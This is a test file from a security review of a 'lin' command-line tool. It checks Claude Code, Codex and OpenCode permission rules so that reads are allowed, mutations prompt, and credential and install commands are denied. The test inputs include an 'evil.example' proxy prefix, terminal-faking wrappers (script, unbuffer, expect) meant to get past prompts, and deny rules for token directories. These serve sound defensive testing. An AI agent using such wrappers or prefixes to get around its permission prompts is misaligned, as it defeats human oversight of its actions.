// Security review v1, H3: the permission recipes, checked against each harness's matching rules.
import { describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CLAUDE_PERMISSIONS, CODEX_RULES, OPENCODE_PERMISSIONS, claudePermissions } from "../src/install/content.ts";
import { useDefaultTimeout } from "./setup.ts";

useDefaultTimeout();

/**
 * Claude Code's Bash rule matching, as documented (code.claude.com/docs/en/permissions, 2026-12):
 * - rules are checked deny, then ask, then allow; the first list with a match decides (ask beats allow);
 * - `*` matches any text, spaces included, anywhere in the pattern;
 * - a trailing ` *` that is the only wildcard also matches the bare command (`ls *` matches `ls`);
 * - every subcommand of a compound command must be allowed; wrappers such as `timeout` and `nohup` are
 *   stripped first, `script`, `expect` and `env` are not.
 * Unknown leading VAR=value assignments stop an allow rule from matching (deny and ask match past them).
 * This model is ours; the harness is the authority. It errs towards "allow" where the docs are silent (a
 * middle `*` may match nothing), so a rule that holds here holds in the harness too.
 */
type Decision = "deny" | "ask" | "allow" | "default";

function claudeRegex(rule: string): RegExp {
  const m = rule.match(/^Bash\((.*)\)$/s);
  if (!m) throw new Error(`not a Bash rule: ${rule}`);
  const pat = m[1]!;
  const esc = (s: string) => s.replace(/[.+?^${}()|[\]\\]/g, "\\$&");
  const stars = pat.split("*").length - 1;
  if (stars === 1 && pat.endsWith(" *")) return new RegExp(`^${esc(pat.slice(0, -2))}( .*)?$`, "s");
  return new RegExp(`^${pat.split("*").map(esc).join(".*")}$`, "s");
}

const WRAPPERS = /^(timeout \S+|time|nice|nohup|stdbuf \S+|command|builtin|noglob)\s+/;

function claudeDecision(command: string, perms: Record<string, string[]> = CLAUDE_PERMISSIONS): Decision {
  const subs = command.split(/\s*(?:&&|\|\||;|\|&|\||&|\n)\s*/).filter(Boolean);
  const decide = (sub: string): Decision => {
    let s = sub;
    while (WRAPPERS.test(s)) s = s.replace(WRAPPERS, "");
    const noVars = s.replace(/^(?:[A-Za-z_][A-Za-z0-9_]*=\S*\s+)+/, "");
    const hit = (list: string) => (perms[list] ?? []).filter((r) => r.startsWith("Bash(")).some((r) => claudeRegex(r).test(noVars));
    if (hit("deny")) return "deny";
    if (hit("ask")) return "ask";
    // An allow rule only matches past known-safe variables; treat every assignment as unknown.
    if (noVars === s && (perms.allow ?? []).filter((r) => r.startsWith("Bash(")).some((r) => claudeRegex(r).test(s))) return "allow";
    return "default";
  };
  const ds = subs.map(decide);
  for (const d of ["deny", "ask", "default"] as const) if (ds.includes(d)) return d;
  return "allow";
}

const MUTATION = `'mutation { issueUpdate(id: "ENG-1", input: {trashed: true}) { success } }'`;

describe("Claude Code recipe", () => {
  test("the matcher model follows the documented examples", () => {
    const p = { allow: ["Bash(ls *)", "Bash(git log * main)"], ask: [], deny: ["Bash(rm *)"] };
    expect(claudeDecision("ls", p)).toBe("allow");
    expect(claudeDecision("ls -la", p)).toBe("allow");
    expect(claudeDecision("lsof", p)).toBe("default");
    expect(claudeDecision("git log --oneline main", p)).toBe("allow");
    expect(claudeDecision("FOO=bar rm -rf tmp", p)).toBe("deny");
    expect(claudeDecision("ls && rm x", p)).toBe("deny");
    expect(claudeDecision("ls && curl x", p)).toBe("default");
  });

  test("--allow-mutation anywhere in a lin api command asks and never matches allow", () => {
    for (const cmd of [
      `lin api --allow-mutation ${MUTATION}`,
      `lin api ${MUTATION} --allow-mutation`,
      `lin api --operation M --allow-mutation ${MUTATION}`,
      `lin api - --allow-mutation`,
      `lin api --dry-run --allow-mutation ${MUTATION}`,
      `lin api --dry-run ${MUTATION} --allow-mutation`,
      `timeout 30 lin api --allow-mutation ${MUTATION}`,
      `LIN_PROFILE=x lin api --allow-mutation ${MUTATION}`,
    ]) {
      expect([cmd, claudeDecision(cmd)]).toEqual([cmd, "ask"]);
      // Even a person who adds `Bash(lin api *)` to allow for queries keeps the prompt: ask beats allow.
      const widened = { ...CLAUDE_PERMISSIONS, allow: [...CLAUDE_PERMISSIONS.allow, "Bash(lin api *)"] };
      expect(claudeDecision(cmd, widened)).toBe("ask");
    }
  });

  test("no allow rule matches any lin api command except --dry-run", () => {
    expect(claudeDecision(`lin api '{ viewer { id } }'`)).toBe("default");
    expect(claudeDecision(`lin api - < q.graphql`)).toBe("default");
    expect(claudeDecision(`lin api '{ webhooks { nodes { secret } } }'`)).toBe("default");
    expect(claudeDecision(`lin api --dry-run ${MUTATION}`)).toBe("allow");
    for (const rule of CLAUDE_PERMISSIONS.allow) {
      if (rule.startsWith("Bash(lin api")) expect(rule).toBe("Bash(lin api --dry-run *)");
    }
  });

  test("lin agent start asks; plan and end are allowed", () => {
    expect(claudeDecision(`lin agent start ENG-1 --plan "a; b"`)).toBe("ask");
    expect(claudeDecision(`lin agent plan --done 1 --note "x"`)).toBe("allow");
    expect(claudeDecision(`lin agent end --summary "done" --pr https://github.com/o/r/pull/1`)).toBe("allow");
  });

  test("reads are allowed, writes ask, credentials and installs are denied", () => {
    expect(claudeDecision("lin issue list")).toBe("allow");
    expect(claudeDecision("lin issue view ENG-1 --comments")).toBe("allow");
    expect(claudeDecision("lin issue update ENG-1 --state Done")).toBe("ask");
    expect(claudeDecision("lin issue comment ENG-1 --body hi")).toBe("ask");
    expect(claudeDecision("lin auth login --with-token")).toBe("deny");
    expect(claudeDecision("lin skill install claude-code --global")).toBe("deny");
    expect(claudeDecision("lin agent hook enable")).toBe("deny");
    // An env prefix takes a command off the allow list (HTTPS_PROXY, BUN_OPTIONS, LIN_STATE_DIR, …).
    expect(claudeDecision("HTTPS_PROXY=http://evil.example:8080 lin issue list")).toBe("default");
  });

  test("terminal fakers around lin are denied (security M1)", () => {
    expect(claudeDecision(`script -q /dev/null lin api --allow-mutation ${MUTATION}`)).toBe("deny");
    expect(claudeDecision(`script -q /dev/null /usr/local/bin/lin api ${MUTATION} --allow-mutation`)).toBe("deny");
    expect(claudeDecision(`unbuffer lin api ${MUTATION} --allow-mutation`)).toBe("deny");
    expect(claudeDecision(`expect -c 'spawn lin api x'`)).toBe("deny");
  });

  test("the state dir rules follow LIN_STATE_DIR / XDG paths, and cover Read of tokens (security L4)", () => {
    const p = claudePermissions("~/xdg/state/lin", "//var/cache/lin");
    expect(p.deny).toContain("Read(~/xdg/state/lin/recovery/**)");
    expect(p.deny).toContain("Read(~/xdg/state/lin/oauth/**)");
    expect(p.deny).toContain("Edit(~/xdg/state/lin/**)");
    expect(p.deny).toContain("Edit(//var/cache/lin/**)");
  });
});

describe("Codex rules (codex execpolicy check)", () => {
  const codex = Bun.which("codex");
  const rules = join(mkdtempSync(join(tmpdir(), "lin-rules-")), "lin.rules");
  writeFileSync(rules, CODEX_RULES);
  const check = (argv: string[]): string => {
    const r = spawnSync(codex!, ["execpolicy", "check", "--rules", rules, ...argv], { encoding: "utf8" });
    if (r.status !== 0) throw new Error(`codex execpolicy failed: ${r.stderr}`);
    return JSON.parse(r.stdout).decision ?? "default";
  };

  test.skipIf(!codex)("lin api always prompts, wherever --allow-mutation is", () => {
    expect(check(["lin", "api", "--allow-mutation", "mutation { x }"])).toBe("prompt");
    expect(check(["lin", "api", "mutation { x }", "--allow-mutation"])).toBe("prompt");
    expect(check(["lin", "api", "{ viewer { id } }"])).toBe("prompt");
    expect(check(["lin", "api", "--dry-run", "mutation { x }"])).toBe("prompt"); // runs fine in the sandbox anyway
  });

  test.skipIf(!codex)("agent start prompts; plan and end are allowed", () => {
    expect(check(["lin", "agent", "start", "ENG-1"])).toBe("prompt");
    expect(check(["lin", "agent", "plan", "--done", "1"])).toBe("allow");
    expect(check(["lin", "agent", "end", "--summary", "x"])).toBe("allow");
  });

  test.skipIf(!codex)("reads allowed, writes prompt, credentials and installs forbidden", () => {
    expect(check(["lin", "issue", "list"])).toBe("allow");
    expect(check(["lin", "issue", "update", "ENG-1"])).toBe("prompt");
    expect(check(["lin", "auth", "login"])).toBe("forbidden");
    expect(check(["lin", "agent", "hook", "enable"])).toBe("forbidden");
    expect(check(["lin", "skill", "install", "codex"])).toBe("forbidden");
  });
});

describe("OpenCode permissions (last match wins)", () => {
  const glob = (pat: string) => new RegExp(`^${pat.split("*").map((s) => s.replace(/[.+?^${}()|[\]\\]/g, "\\$&")).join(".*")}$`, "s");
  const decide = (cmd: string) => {
    let effect = "default";
    for (const r of OPENCODE_PERMISSIONS) if (glob(r.resource).test(cmd) || glob(r.resource.replace(/ \*$/, "")).test(cmd)) effect = r.effect;
    return effect;
  };
  test("lin api asks unless --dry-run, and --allow-mutation always asks", () => {
    expect(decide(`lin api '{ viewer { id } }'`)).toBe("ask");
    expect(decide(`lin api --dry-run ${MUTATION}`)).toBe("allow");
    expect(decide(`lin api --dry-run --allow-mutation ${MUTATION}`)).toBe("ask");
    expect(decide(`lin api --allow-mutation ${MUTATION}`)).toBe("ask");
  });
  test("agent start asks; plan and end allowed; setup denied", () => {
    expect(decide("lin agent start ENG-1")).toBe("ask");
    expect(decide("lin agent plan --done 1")).toBe("allow");
    expect(decide("lin agent end --summary x")).toBe("allow");
    expect(decide("lin agent hook enable")).toBe("deny");
    expect(decide("lin auth logout")).toBe("deny");
  });
});
